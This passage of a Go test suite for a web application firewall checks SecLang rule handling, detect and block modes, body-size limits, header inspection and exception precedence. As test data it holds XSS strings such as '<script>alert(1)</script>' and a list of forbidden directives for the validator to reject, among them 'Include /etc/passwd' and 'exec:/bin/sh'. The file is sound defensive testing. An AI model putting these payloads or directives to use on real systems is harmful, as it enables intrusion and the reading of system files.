		// Chained header rule (User-Agent + X-Forwarded-Host) with lowercase transform
		`SecRule REQUEST_HEADERS:User-Agent "@contains exploitbot" "id:10010,phase:1,deny,status:403,t:none,t:lowercase,chain"`,
		`SecRule REQUEST_HEADERS:X-Forwarded-Host "@streq evil.example" "t:none,t:lowercase"`,
		// Cookie selector
		`SecRule REQUEST_COOKIES:role "@streq superadmin" "id:10011,phase:1,deny,status:403,t:none"`,
		// Method selector
		`SecRule REQUEST_METHOD "@streq TRACE" "id:10012,phase:1,deny,status:403,t:none"`,
		// Query ARGS with htmlEntityDecode transform
		`SecRule ARGS:q "@contains <img" "id:10013,phase:2,deny,status:403,t:none,t:htmlEntityDecode,t:lowercase"`,
		// JSON body selector
		`SecRule ARGS:json.role "@streq root" "id:10014,phase:2,deny,status:403,t:none"`,
		// XML body selector
		`SecRule XML:/* "@contains forbidden-xml" "id:10015,phase:2,deny,status:403,t:none"`,
		// Rule that can be disabled on /api/notes via ctl:ruleRemoveById
		`SecRule REQUEST_URI "@beginsWith /api/notes" "id:10001,phase:1,pass,nolog,ctl:ruleRemoveById=941100"`,
		`SecRule ARGS:json.note "@contains trigger-941100" "id:941100,phase:2,deny,status:403,t:none"`,
		// Non-disruptive pass+log rule
		`SecRule REQUEST_HEADERS:X-Audit-Tag "@streq watch" "id:10020,phase:1,pass,log,t:none"`,
	}
	rawPolicy, err := json.Marshal(map[string]any{
		"waf":          "block",
		"secLangRules": secRules,
	})
	if err != nil {
		t.Fatal(err)
	}

	cases := []struct {
		name       string
		method     string
		target     string
		route      string
		media      string
		body       string
		headers    http.Header
		wantAllow  bool
		wantStatus int
		wantMatch  string
		wantAction string
	}{
		{
			name:       "chained headers match both",
			method:     "GET",
			target:     "/app",
			route:      "app",
			headers:    http.Header{"User-Agent": {"ExploitBot/1.0"}, "X-Forwarded-Host": {"EVIL.EXAMPLE"}},
			wantAllow:  false,
			wantStatus: 403,
			wantMatch:  "10010",
			wantAction: "deny",
		},
		{
			name:       "chained headers partial does not match",
			method:     "GET",
			target:     "/app",
			route:      "app",
			headers:    http.Header{"User-Agent": {"ExploitBot/1.0"}, "X-Forwarded-Host": {"safe.example"}},
			wantAllow:  true,
			wantStatus: 200,
		},
		{
			name:       "cookie match",
			method:     "GET",
			target:     "/app",
			route:      "app",
			headers:    http.Header{"Cookie": {"role=superadmin; theme=dark"}},
			wantAllow:  false,
			wantStatus: 403,
			wantMatch:  "10011",
			wantAction: "deny",
		},
		{
			name:       "method match",
			method:     "TRACE",
			target:     "/app",
			route:      "app",
			wantAllow:  false,
			wantStatus: 403,
			wantMatch:  "10012",
			wantAction: "deny",
		},
		{
			name:       "args htmlEntityDecode transform",
			method:     "GET",
			target:     "/search?q=%26lt%3BIMG",
			route:      "search",
			wantAllow:  false,
			wantStatus: 403,
			wantMatch:  "10013",
			wantAction: "deny",
		},
		{
			name:       "json body field match",
			method:     "POST",
			target:     "/api/users",
			route:      "api/users",
			media:      "application/json",
			body:       `{"role":"root","secret":"do-not-leak"}`,
			wantAllow:  false,
			wantStatus: 403,
			wantMatch:  "10014",
			wantAction: "deny",
		},
		{
			name:       "xml body match",
			method:     "POST",
			target:     "/api/xml",
			route:      "api/xml",
			media:      "application/xml",
			body:       `<note><text>forbidden-xml</text><secret>do-not-leak</secret></note>`,
			wantAllow:  false,
			wantStatus: 403,
			wantMatch:  "10015",
			wantAction: "deny",
		},
		{
			name:       "ctl ruleRemoveById allows /api/notes",
			method:     "POST",
			target:     "/api/notes",
			route:      "api/notes",
			media:      "application/json",
			body:       `{"note":"trigger-941100"}`,
			wantAllow:  true,
			wantStatus: 200,
		},
		{
			name:       "rule 941100 still blocks /api/other",
			method:     "POST",
			target:     "/api/other",
			route:      "api/other",
			media:      "application/json",
			body:       `{"note":"trigger-941100"}`,
			wantAllow:  false,
			wantStatus: 403,
			wantMatch:  "941100",
			wantAction: "deny",
		},
		{
			name:       "pass log rule records match without blocking",
			method:     "GET",
			target:     "/app",
			route:      "app",
			headers:    http.Header{"X-Audit-Tag": {"watch"}},
			wantAllow:  true,
			wantStatus: 200,
			wantMatch:  "10020",
			wantAction: "log",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			e := &Engine{layers: map[string]string{"*": string(rawPolicy)}, cache: map[string]*policy{}}
			var bodyReader io.Reader
			if tc.body != "" {
				bodyReader = strings.NewReader(tc.body)
			}
			r := httptest.NewRequest(tc.method, tc.target, bodyReader)
			if tc.media != "" {
				r.Header.Set("Content-Type", tc.media)
			}
			for k, vals := range tc.headers {
				for _, v := range vals {
					r.Header.Add(k, v)
				}
			}
			w := httptest.NewRecorder()
			allowed := allowedRequest(e, w, r, "lab", "site", tc.route)
			if allowed != tc.wantAllow || w.Code != tc.wantStatus {
				t.Fatalf("got allowed=%v status=%d, want allowed=%v status=%d", allowed, w.Code, tc.wantAllow, tc.wantStatus)
			}
			if tc.body != "" {
				replayed, err := io.ReadAll(r.Body)
				if err != nil || string(replayed) != tc.body {
					t.Fatalf("body replay mismatch: got %q want %q", string(replayed), tc.body)
				}
			}
			view := e.Events(state.Identity{Global: true}, "")
			if len(view.Events) != 1 {
				t.Fatalf("expected 1 event, got %d", len(view.Events))
			}
			ev := view.Events[0]
			if tc.wantMatch != "" {
				found := false
				for _, m := range ev.Matches {
					if m.ID == tc.wantMatch && m.Action == tc.wantAction {
						found = true
					}
				}
				if !found {
					t.Fatalf("expected match id=%s action=%s, got %+v", tc.wantMatch, tc.wantAction, ev.Matches)
				}
			}
			encoded, _ := json.Marshal(view)
			for _, sensitive := range []string{"do-not-leak", "superadmin", "ExploitBot", "EVIL.EXAMPLE", "forbidden-xml"} {
				if strings.Contains(string(encoded), sensitive) {
					t.Fatalf("event leaked sensitive value %q: %s", sensitive, string(encoded))
				}
			}
		})
	}
}

func TestSecLangValidationAndAllowlist(t *testing.T) {
	// 64 valid directives should compile.
	valid64 := make([]string, 64)
	for i := range valid64 {
		valid64[i] = `SecRule REQUEST_HEADERS:X-Test "@streq match" "id:` + strings.TrimSpace(strconv.Itoa(20000+i)) + `,phase:1,pass,log,t:none"`
	}
	raw64, _ := json.Marshal(map[string]any{"secLangRules": valid64})
	if _, _, err := merge(defaults(), "*", string(raw64)); err != nil {
		t.Fatalf("64 valid directives rejected: %v", err)
	}

	// 65 directives must be rejected.
	invalid65 := append(append([]string(nil), valid64...), `SecRule REQUEST_HEADERS:X-Test "@streq match" "id:20999,phase:1,pass,log,t:none"`)
	raw65, _ := json.Marshal(map[string]any{"secLangRules": invalid65})
	if _, _, err := merge(defaults(), "*", string(raw65)); err == nil || !errors.Is(err, ErrPolicy) {
		t.Fatalf("65 directives accepted: %v", err)
	}

	// SecRuleRemoveById and SecRuleUpdateTargetById are allowed.
	allowedDirectives, _ := json.Marshal(map[string]any{
		"secLangRules": []string{
			`SecRule REQUEST_HEADERS:X-Test "@streq a" "id:30001,phase:1,deny,t:none"`,
			`SecRuleUpdateTargetById 30001 "!REQUEST_HEADERS:X-Ignore"`,
			`SecRuleRemoveById 30001`,
		},
	})
	if _, _, err := merge(defaults(), "*", string(allowedDirectives)); err != nil {
		t.Fatalf("allowlisted directives rejected: %v", err)
	}

	// Forbidden directives, operators, actions, and syntax errors must be rejected.
	forbidden := []string{
		`Include /etc/passwd`,
		`SecRuleEngine On`,
		`SecAuditLog /tmp/audit.log`,
		`SecDataDir /tmp`,
		`SecAction "id:30010,phase:1,pass"`,
		`SecRule REQUEST_URI "@inspectFile /bin/true" "id:30011,phase:1,deny"`,
		`SecRule REQUEST_URI "@pmFromFile /etc/hosts" "id:30012,phase:1,deny"`,
		`SecRule REQUEST_URI "@ipMatchFromFile /etc/hosts" "id:30013,phase:1,deny"`,
		`SecRule REQUEST_URI "@streq /a" "id:30014,phase:1,pass,ctl:ruleEngine=On"`,
		`SecRule REQUEST_URI "@streq /a" "id:30015,phase:1,pass,ctl:auditEngine=On"`,
		`SecRule REQUEST_URI "@streq /a" "id:30016,phase:1,pass,exec:/bin/sh"`,
		`SecRule REQUEST_URI "@rx [" "id:30017,phase:1,deny"`,
		`SecRule INVALID_SYNTAX`,
		``,
	}
	for _, dir := range forbidden {
		payload, _ := json.Marshal(map[string]any{"secLangRules": []string{dir}})
		if _, _, err := merge(defaults(), "*", string(payload)); err == nil || !errors.Is(err, ErrPolicy) {
			t.Fatalf("forbidden/invalid directive %q was accepted: err=%v", dir, err)
		}
	}
}

func TestSecLangDetectModeIsolationAndNoBans(t *testing.T) {
	db, err := state.Open(filepath.Join(t.TempDir(), "state"), "")
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	if _, err = db.CreateEnvironment("owner", "lab", "Lab"); err != nil {
		t.Fatal(err)
	}
	if err = db.ConfigureApp("owner", "lab", "site", state.Config{Kind: "static"}, true); err != nil {
		t.Fatal(err)
	}
	detectPolicy, _ := json.Marshal(map[string]any{
		"waf":          "detect",
		"banAfter":     1,
		"secLangRules": []string{`SecRule REQUEST_HEADERS:X-Exploit "@streq 1" "id:40001,phase:1,deny,status:403,t:none"`},
	})
	if err = db.SavePolicy("owner", "lab", string(detectPolicy)); err != nil {
		t.Fatal(err)
	}
	e, err := New(db)
	if err != nil {
		t.Fatal(err)
	}
	for range 3 {
		r := httptest.NewRequest("GET", "/test", nil)
		r.RemoteAddr = "192.0.2.99:1234"
		r.Header.Set("X-Exploit", "1")
		w := httptest.NewRecorder()
		if !allowedRequest(e, w, r, "lab", "site", "test") || w.Code != 200 {
			t.Fatalf("detect mode blocked request: status=%d", w.Code)
		}
	}
	if active, _ := e.SecuritySignals(time.Now()); len(active) != 0 {
		t.Fatalf("detect mode issued bans: %+v", active)
	}
	view := e.Events(state.Identity{Global: true}, "")
	if len(view.Events) != 3 || view.Events[0].Action != "detected" {
		t.Fatalf("expected detected events in detect mode, got %+v", view.Events)
	}
}

func TestSecLangPreviewWeakerAndCorruptRecovery(t *testing.T) {
	db, err := state.Open(filepath.Join(t.TempDir(), "state"), "")
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	if _, err = db.CreateEnvironment("owner", "lab", "Lab"); err != nil {
		t.Fatal(err)
	}
	for _, app := range []string{"one", "two"} {
		if err = db.ConfigureApp("owner", "lab", app, state.Config{Kind: "static"}, true); err != nil {
			t.Fatal(err)
		}
	}
	e, err := New(db)
	if err != nil {
		t.Fatal(err)
	}

	// Inspect and save global block policy with a SecLang rule.
	inspected, err := e.Edit("owner", Input{Action: "inspect"})
	if err != nil {
		t.Fatal(err)
	}
	baseSettings := Patch{
		"waf": json.RawMessage(`"block"`),
		"secLangRules": json.RawMessage(`[
			"SecRule ARGS:json.note \"@contains bad\" \"id:941100,phase:2,deny,status:403,t:none\""
		]`),
	}
	preview, err := e.Edit("owner", Input{
		Action:   "preview",
		Revision: inspected.Revision,
		Settings: baseSettings,
		Sample: &Sample{
			Address: "192.0.2.10",
			Method:  "POST",
			Path:    "/api/notes",
			Headers: map[string]string{"Content-Type": "application/json"},
			Body:    `{"note":"bad"}`,
		},
	})
	if err != nil || preview.Decision != "WAF block" || len(preview.Matches) != 1 || preview.Matches[0].ID != "941100" {
		t.Fatalf("unexpected preview result: view=%+v err=%v", preview, err)
	}
	if _, err = e.Edit("owner", Input{Action: "save", Revision: inspected.Revision, Settings: baseSettings}); err != nil {
		t.Fatal(err)
	}

	// Override on lab/one adding ctl:ruleRemoveById for /api/notes -> preview becomes allowed + weaker warning!
	appInspected, err := e.Edit("owner", Input{Action: "inspect", Environment: "lab", App: "one"})
	if err != nil {
		t.Fatal(err)
	}
	tunedSettings := Patch{
		"secLangRules": json.RawMessage(`[
			"SecRule REQUEST_URI \"@beginsWith /api/notes\" \"id:10001,phase:1,pass,nolog,ctl:ruleRemoveById=941100\"",
			"SecRule ARGS:json.note \"@contains bad\" \"id:941100,phase:2,deny,status:403,t:none\""
		]`),
	}
	tunedPreview, err := e.Edit("owner", Input{
		Action:      "preview",
		Environment: "lab",
		App:         "one",
		Revision:    appInspected.Revision,
		Settings:    tunedSettings,
		Sample: &Sample{
			Address: "192.0.2.10",
			Method:  "POST",
			Path:    "/api/notes",
			Headers: map[string]string{"Content-Type": "application/json"},
			Body:    `{"note":"bad"}`,
		},
	})
	if err != nil || tunedPreview.Decision != "allowed" || tunedPreview.Warning == "" {
		t.Fatalf("expected allowed + weaker warning for tuned preview, got view=%+v err=%v", tunedPreview, err)
	}

	// Corrupt stored SecLang policy must be isolated on startup without affecting sibling app.
	if err = db.SavePolicy("owner", "lab/one", `{"secLangRules":["Include /etc/passwd"]}`); err != nil {
		t.Fatal(err)
	}
	e, err = New(db)
	if err != nil {
		t.Fatalf("startup failed with corrupt SecLang policy: %v", err)
	}
	if !e.lookup("lab", "one").Invalid || e.lookup("lab", "two").Invalid {
		t.Fatalf("corrupt SecLang policy was not isolated")
	}
}

func TestBodyInspectionLimitsAndOverflowGuardrails(t *testing.T) {
	// Validation of bodyInspectBytes and bodyOverflow.
	for _, raw := range []string{
		`{"bodyInspectBytes":512}`,
		`{"bodyInspectBytes":1048577}`,
		`{"bodyOverflow":"invalid"}`,
	} {
		if _, _, err := merge(defaults(), "*", raw); err != ErrPolicy {
			t.Fatalf("expected ErrPolicy for %s, got %v", raw, err)
		}
	}
	if _, _, err := merge(defaults(), "*", `{"bodyInspectBytes":1048576,"bodyOverflow":"block"}`); err != nil {
		t.Fatalf("expected 1 MiB bodyInspectBytes and block overflow to be accepted, got %v", err)
	}

	// weaker() flags lowering bodyInspectBytes and relaxing bodyOverflow.
	base := defaults()
	base.BodyInspectBytes = 262144
	base.BodyOverflow = "block"
	lowerInspect := base
	lowerInspect.BodyInspectBytes = 131072
	if !weaker(base, lowerInspect) {
		t.Fatal("expected lowering bodyInspectBytes to be flagged as weaker")
	}
	higherInspect := base
	higherInspect.BodyInspectBytes = 524288
	if weaker(base, higherInspect) {
		t.Fatal("expected raising bodyInspectBytes not to be flagged as weaker")
	}
	detectOverflow := base
	detectOverflow.BodyOverflow = "detect"
	if !weaker(base, detectOverflow) {
		t.Fatal("expected relaxing bodyOverflow from block to detect to be weaker")
	}
	allowOverflow := defaults()
	allowOverflow.BodyOverflow = "allow"
	if !weaker(defaults(), allowOverflow) {
		t.Fatal("expected relaxing bodyOverflow from detect to allow to be weaker")
	}
	stricterOverflow := defaults()
	stricterOverflow.BodyOverflow = "block"
	if weaker(defaults(), stricterOverflow) {
		t.Fatal("expected tightening bodyOverflow from detect to block not to be weaker")
	}

	// Detect-first overflow, overflow blocking, allow mode, and decompressed overflow (gzip + deflate).
	paddedRaw := strings.Repeat("a", 4096) + "<script>alert(1)</script>"
	paddedGzip := gzipBytes(t, strings.Repeat("b", 8192)+"<script>alert(1)</script>")
	paddedDeflate := zlibBytes(t, strings.Repeat("c", 8192)+"<script>alert(1)</script>")

	cases := []struct {
		name               string
		policyJSON         string
		media              string
		encoding           string
		body               string
		wantAllowed        bool
		wantStatus         int
		wantAction         string
		wantBodyInspection string
		wantMatchID        string
	}{
		{
			name:               "raw overflow detect mode allows and records body-truncated",
			policyJSON:         `{"waf":"block","bodyInspectBytes":4096,"bodyOverflow":"detect","banAfter":1}`,
			media:              "text/plain",
			body:               paddedRaw,
			wantAllowed:        true,
			wantStatus:         200,
			wantAction:         "detected",
			wantBodyInspection: "truncated",
			wantMatchID:        "body-truncated",
		},
		{
			name:               "raw overflow block mode fails closed with 413 when waf is block",
			policyJSON:         `{"waf":"block","bodyInspectBytes":4096,"bodyOverflow":"block","banAfter":1}`,
			media:              "text/plain",
			body:               paddedRaw,
			wantAllowed:        false,
			wantStatus:         413,
			wantAction:         "blocked",
			wantBodyInspection: "truncated",
			wantMatchID:        "body-truncated",
		},
		{
			name:               "raw overflow block mode stays detect-only when waf is detect",
			policyJSON:         `{"waf":"detect","bodyInspectBytes":4096,"bodyOverflow":"block","banAfter":1}`,
			media:              "text/plain",
			body:               paddedRaw,
			wantAllowed:        true,
			wantStatus:         200,
			wantAction:         "detected",
			wantBodyInspection: "truncated",
			wantMatchID:        "body-truncated",
		},
		{
			name:               "raw overflow allow mode records truncated telemetry without detection",
			policyJSON:         `{"waf":"block","bodyInspectBytes":4096,"bodyOverflow":"allow"}`,
			media:              "text/plain",
			body:               paddedRaw,
			wantAllowed:        true,
			wantStatus:         200,
			wantAction:         "allowed",
			wantBodyInspection: "truncated",
		},
		{
			name:               "larger bodyInspectBytes catches attack past 4096 bytes",
			policyJSON:         `{"waf":"block","bodyInspectBytes":16384,"bodyOverflow":"detect"}`,
			media:              "text/plain",
			body:               paddedRaw,
			wantAllowed:        false,
			wantStatus:         403,
			wantAction:         "blocked",
			wantBodyInspection: "inspected",
			wantMatchID:        "script-element",
		},
		{
			name:               "gzip decompressed overflow detect mode",
			policyJSON:         `{"waf":"block","bodyInspectBytes":4096,"bodyOverflow":"detect","banAfter":1}`,
			media:              "text/plain",
			encoding:           "gzip",
			body:               paddedGzip,
			wantAllowed:        true,
			wantStatus:         200,
			wantAction:         "detected",
			wantBodyInspection: "decompressed-overflow",
			wantMatchID:        "decompressed-overflow",
		},
		{
			name:               "gzip decompressed overflow block mode",
			policyJSON:         `{"waf":"block","bodyInspectBytes":4096,"bodyOverflow":"block"}`,
			media:              "text/plain",
			encoding:           "gzip",
			body:               paddedGzip,
			wantAllowed:        false,
			wantStatus:         413,
			wantAction:         "blocked",
			wantBodyInspection: "decompressed-overflow",
			wantMatchID:        "decompressed-overflow",
		},
		{
			name:               "deflate decompressed overflow detect mode",
			policyJSON:         `{"waf":"block","bodyInspectBytes":4096,"bodyOverflow":"detect","banAfter":1}`,
			media:              "text/plain",
			encoding:           "deflate",
			body:               paddedDeflate,
			wantAllowed:        true,
			wantStatus:         200,
			wantAction:         "detected",
			wantBodyInspection: "decompressed-overflow",
			wantMatchID:        "decompressed-overflow",
		},
		{
			name:               "deflate decompressed overflow block mode",
			policyJSON:         `{"waf":"block","bodyInspectBytes":4096,"bodyOverflow":"block"}`,
			media:              "text/plain",
			encoding:           "deflate",
			body:               paddedDeflate,
			wantAllowed:        false,
			wantStatus:         413,
			wantAction:         "blocked",
			wantBodyInspection: "decompressed-overflow",
			wantMatchID:        "decompressed-overflow",
		},
		{
			name:               "missing content-type benign body emits detect-only signal without block or ban",
			policyJSON:         `{"waf":"block","banAfter":1}`,
			media:              "",
			body:               `hello benign body`,
			wantAllowed:        true,
			wantStatus:         200,
			wantAction:         "detected",
			wantBodyInspection: "inspected",
			wantMatchID:        "missing-content-type",
		},
		{
			name:               "malformed content-type benign body emits detect-only signal without block or ban",
			policyJSON:         `{"waf":"block","banAfter":1}`,
			media:              "not/valid; ===",
			body:               `hello benign body`,
			wantAllowed:        true,
			wantStatus:         200,
			wantAction:         "detected",
			wantBodyInspection: "inspected",
			wantMatchID:        "malformed-content-type",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			e := &Engine{layers: map[string]string{"*": tc.policyJSON}, cache: map[string]*policy{}}
			r := httptest.NewRequest("POST", "/submit", strings.NewReader(tc.body))
			r.RemoteAddr = "192.0.2.55:12345"
			if tc.media != "" {
				r.Header.Set("Content-Type", tc.media)
			}
			if tc.encoding != "" {
				r.Header.Set("Content-Encoding", tc.encoding)
			}
			w := httptest.NewRecorder()
			gotAllowed := allowedRequest(e, w, r, "lab", "site", "submit")
			if gotAllowed != tc.wantAllowed || w.Code != tc.wantStatus {
				t.Fatalf("got allowed=%v status=%d, want allowed=%v status=%d", gotAllowed, w.Code, tc.wantAllowed, tc.wantStatus)
			}
			replayed, err := io.ReadAll(r.Body)
			if err != nil || string(replayed) != tc.body {
				t.Fatalf("upstream body replay mismatch: len=%d want=%d err=%v", len(replayed), len(tc.body), err)
			}
			view := e.Events(state.Identity{Global: true}, "")
			if len(view.Events) != 1 {
				t.Fatalf("expected 1 event, got %d", len(view.Events))
			}
			ev := view.Events[0]
			if ev.Action != tc.wantAction || ev.BodyInspection != tc.wantBodyInspection {
				t.Fatalf("unexpected event: action=%s bodyInspection=%s want action=%s bodyInspection=%s", ev.Action, ev.BodyInspection, tc.wantAction, tc.wantBodyInspection)
			}
			if tc.wantMatchID != "" {
				found := false
				for _, m := range ev.Matches {
					if m.ID == tc.wantMatchID {
						found = true
					}
				}
				if !found {
					t.Fatalf("expected match %q in %+v", tc.wantMatchID, ev.Matches)
				}
			}
			if tc.wantAllowed {
				if active, _ := e.SecuritySignals(time.Now()); len(active) != 0 {
					t.Fatalf("detect-only event unexpectedly issued a ban: %+v", active)
				}
			}
		})
	}
}

func TestInspectHTTPRequestDoesNotMutateHeadersAndInspectsFallbackHost(t *testing.T) {
	p, view := resolve(map[string]string{"*": `{
		"waf": "block",
		"secLangRules": [
			"SecRule REQUEST_HEADERS:Host \"@contains coraza-host-marker\" \"id:41001,phase:1,deny,status:403,t:none\""
		]
	}`}, "", "")
	if view.Invalid {
		t.Fatal("invalid policy")
	}

	// 1. r.Host attack is detected by RE2 without mutating r.Header.
	req := httptest.NewRequest("GET", "http://evil.example/test", nil)
	req.Host = "<script>alert(1)</script>"
	req.Header.Del("Host")
	req.Header.Set("X-Trace", "keep-me")
	origLen := len(req.Header)

	res, _, err := p.inspectHTTPRequest("GET", "/test", netip.MustParseAddr("192.0.2.10"), req)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if _, hasHost := req.Header["Host"]; hasHost {
		t.Fatalf("inspectHTTPRequest mutated r.Header by adding Host: %+v", req.Header)
	}
	if len(req.Header) != origLen || req.Header.Get("X-Trace") != "keep-me" {
		t.Fatalf("inspectHTTPRequest unexpectedly mutated r.Header: %+v", req.Header)
	}
	foundScript := false
	for _, m := range res.matches {
		if m.ID == "script-element" && m.Target == "headers" {
			foundScript = true
		}
	}
	if !foundScript {
		t.Fatalf("expected script-element match in fallback Host header, got %+v", res.matches)
	}

	// 2. r.Host attack is detected by Coraza without mutating r.Header.
	reqCoraza := httptest.NewRequest("GET", "http://safe.example/test", nil)
	reqCoraza.Host = "coraza-host-marker.example"
	reqCoraza.Header.Del("Host")
	resCoraza, _, err := p.inspectHTTPRequest("GET", "/test", netip.MustParseAddr("192.0.2.10"), reqCoraza)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if _, hasHost := reqCoraza.Header["Host"]; hasHost {
		t.Fatalf("inspectHTTPRequest mutated r.Header on Coraza path: %+v", reqCoraza.Header)
	}
	foundCoraza := false
	for _, m := range resCoraza.matches {
		if m.ID == "41001" {
			foundCoraza = true
		}
	}
	if !foundCoraza {
		t.Fatalf("expected Coraza rule 41001 match on fallback Host, got %+v", resCoraza.matches)
	}

	// 3. Filtered header path still inspects fallback Host when another header is skipped,
	// and suppresses fallback Host when Host itself is exempted.
	pEx, viewEx := resolve(map[string]string{"*": `{
		"waf": "block",
		"wafExceptions": [
			{"id": "skip-other", "paths": ["/other"], "headers": ["X-Ignored"]},
			{"id": "skip-host", "paths": ["/host-ok"], "headers": ["Host"]}
		]
	}`}, "", "")
	if viewEx.Invalid {
		t.Fatal("invalid exception policy")
	}

	reqFiltered := httptest.NewRequest("GET", "http://safe.example/other", nil)
	reqFiltered.Host = "<script>alert(1)</script>"
	reqFiltered.Header.Del("Host")
	reqFiltered.Header.Set("X-Ignored", "ok")
	resFiltered, _, err := pEx.inspectHTTPRequest("GET", "/other", netip.MustParseAddr("192.0.2.10"), reqFiltered)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if _, hasHost := reqFiltered.Header["Host"]; hasHost {
		t.Fatalf("inspectHTTPRequest mutated r.Header on filtered path: %+v", reqFiltered.Header)
	}
	if resFiltered.score == 0 {
		t.Fatalf("expected fallback Host attack to be caught on filtered header path, got %+v", resFiltered)
	}

	reqHostOK := httptest.NewRequest("GET", "http://safe.example/host-ok", nil)
	reqHostOK.Host = "<script>alert(1)</script>"
	reqHostOK.Header.Del("Host")
	resHostOK, _, err := pEx.inspectHTTPRequest("GET", "/host-ok", netip.MustParseAddr("192.0.2.10"), reqHostOK)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if _, hasHost := reqHostOK.Header["Host"]; hasHost {
		t.Fatalf("inspectHTTPRequest mutated r.Header when Host exempted: %+v", reqHostOK.Header)
	}
	if resHostOK.score != 0 || len(resHostOK.exceptions) != 1 || resHostOK.exceptions[0] != "skip-host" {
		t.Fatalf("expected Host exception to suppress fallback Host, got score=%d exceptions=%+v matches=%+v", resHostOK.score, resHostOK.exceptions, resHostOK.matches)
	}

	// 4. extractHeaderTargets enforces headerInspectionLimit with fallbackHost in sorted key order.
	hdrs := http.Header{
		"A-First": {strings.Repeat("a", headerInspectionLimit-4)},
		"Z-Last":  {"should-be-dropped"},
	}
	vals, _ := extractHeaderTargets(hdrs, "host-value")
	if len(vals) != 2 || len(vals[0]) != headerInspectionLimit-4 || vals[1] != "host" {
		t.Fatalf("unexpected headerInspectionLimit truncation with fallbackHost: %#v", vals)
	}
}

func TestExceptionPrefilterPrecedenceAndCoraza(t *testing.T) {
	// Rule-specific param exception before global param exception on the same param
	// must preserve first-writer-wins label precedence for that rule, while other rules
	// use the shared global exception label.
	rawPolicy := `{
		"waf": "block",
		"ruleOverrides": {"sql-union": "challenge"},
		"secLangRules": [
			"SecRule REQUEST_HEADERS:X-Coraza \"@streq trip\" \"id:42001,phase:1,deny,status:403,t:none\""
		],
		"wafExceptions": [
			{
				"id": "nomatch-method",
				"methods": ["DELETE"],
				"paths": ["/api/items"]
			},
			{
				"id": "rule-param-first",
				"methods": ["POST"],
				"paths": ["/api/items"],
				"ruleIds": ["script-element"],
				"params": ["bio"]
			},
			{
				"id": "global-param",
				"methods": ["POST"],
				"paths": ["/api/items"],
				"params": ["bio"]
			},
			{
				"id": "coraza-scoped",
				"methods": ["POST"],
				"paths": ["/api/coraza-skip"],
				"sources": ["10.0.0.0/8"]
			},
			{
				"id": "rule-full-skip",
				"methods": ["GET"],
				"paths": ["/api/skip-all"],
				"ruleIds": ["script-element"]
			},
			{
				"id": "global-full-skip",
				"methods": ["GET"],
				"paths": ["/api/skip-all"]
			}
		]
	}`
	p, view := resolve(map[string]string{"*": rawPolicy}, "", "")
	if view.Invalid {
		t.Fatal("invalid policy")
	}

	// Case 1: POST /api/items with JSON body containing exempted param "bio" and Coraza header.
	body := `{"bio":"<script>ok</script>","other":"safe"}`
	req := httptest.NewRequest("POST", "http://app.example/api/items", strings.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Coraza", "trip")
	res, _, err := p.inspectHTTPRequest("POST", "/api/items", netip.MustParseAddr("192.0.2.10"), req)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	// Coraza rule 42001 still matches on /api/items because coraza-scoped only applies to /api/coraza-skip.
	if len(res.matches) != 1 || res.matches[0].ID != "42001" {
		t.Fatalf("expected only Coraza rule 42001 to match, got %+v", res.matches)
	}
	// Both rule-param-first (for script-element) and global-param (for other rules) must be recorded,
	// and nomatch-method / coraza-scoped must NOT be recorded.
	for _, want := range []string{"rule-param-first", "global-param"} {
		found := false
		for _, got := range res.exceptions {
			if got == want {
				found = true
				break
			}
		}
		if !found {
			t.Fatalf("expected exception %q in %+v", want, res.exceptions)
		}
	}
	for _, got := range res.exceptions {
		if got == "nomatch-method" || got == "coraza-scoped" {
			t.Fatalf("unexpected non-matching exception recorded: %+v", res.exceptions)
		}
	}

	// Case 2: POST /api/coraza-skip from 10.1.2.3 suppresses Coraza rule 42001 using pre-filtered exception.
	reqCorazaOK := httptest.NewRequest("POST", "http://app.example/api/coraza-skip", nil)
	reqCorazaOK.Header.Set("X-Coraza", "trip")
	resCorazaOK, _, err := p.inspectHTTPRequest("POST", "/api/coraza-skip", netip.MustParseAddr("10.1.2.3"), reqCorazaOK)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if len(resCorazaOK.matches) != 0 || resCorazaOK.score != 0 {
		t.Fatalf("expected Coraza rule 42001 suppressed, got matches=%+v score=%d", resCorazaOK.matches, resCorazaOK.score)
	}
	if len(resCorazaOK.exceptions) != 1 || resCorazaOK.exceptions[0] != "coraza-scoped" {
		t.Fatalf("expected [coraza-scoped], got %+v", resCorazaOK.exceptions)
	}

	// Case 3: POST /api/coraza-skip from outside 10.0.0.0/8 does NOT suppress Coraza rule 42001.
	reqCorazaMiss := httptest.NewRequest("POST", "http://app.example/api/coraza-skip", nil)
	reqCorazaMiss.Header.Set("X-Coraza", "trip")
	resCorazaMiss, _, err := p.inspectHTTPRequest("POST", "/api/coraza-skip", netip.MustParseAddr("192.0.2.99"), reqCorazaMiss)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if len(resCorazaMiss.matches) != 1 || resCorazaMiss.matches[0].ID != "42001" || len(resCorazaMiss.exceptions) != 0 {
		t.Fatalf("expected Coraza rule 42001 to match without exceptions, got matches=%+v exceptions=%+v", resCorazaMiss.matches, resCorazaMiss.exceptions)
	}

	// Case 4: GET /api/skip-all where rule-full-skip precedes global-full-skip.
	reqSkip := httptest.NewRequest("GET", "http://app.example/api/skip-all?q=%3Cscript%3Ealert(1)%3C/script%3E", nil)
	resSkip, _, err := p.inspectHTTPRequest("GET", "/api/skip-all", netip.MustParseAddr("192.0.2.10"), reqSkip)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if resSkip.score != 0 || len(resSkip.matches) != 0 {
		t.Fatalf("expected all rules skipped, got score=%d matches=%+v", resSkip.score, resSkip.matches)
	}
	if len(resSkip.exceptions) != 2 || resSkip.exceptions[0] != "rule-full-skip" || resSkip.exceptions[1] != "global-full-skip" {
		t.Fatalf("expected [rule-full-skip global-full-skip], got %+v", resSkip.exceptions)
	}
}

func TestLazyTargetCacheEquivalenceAndSingleParse(t *testing.T) {
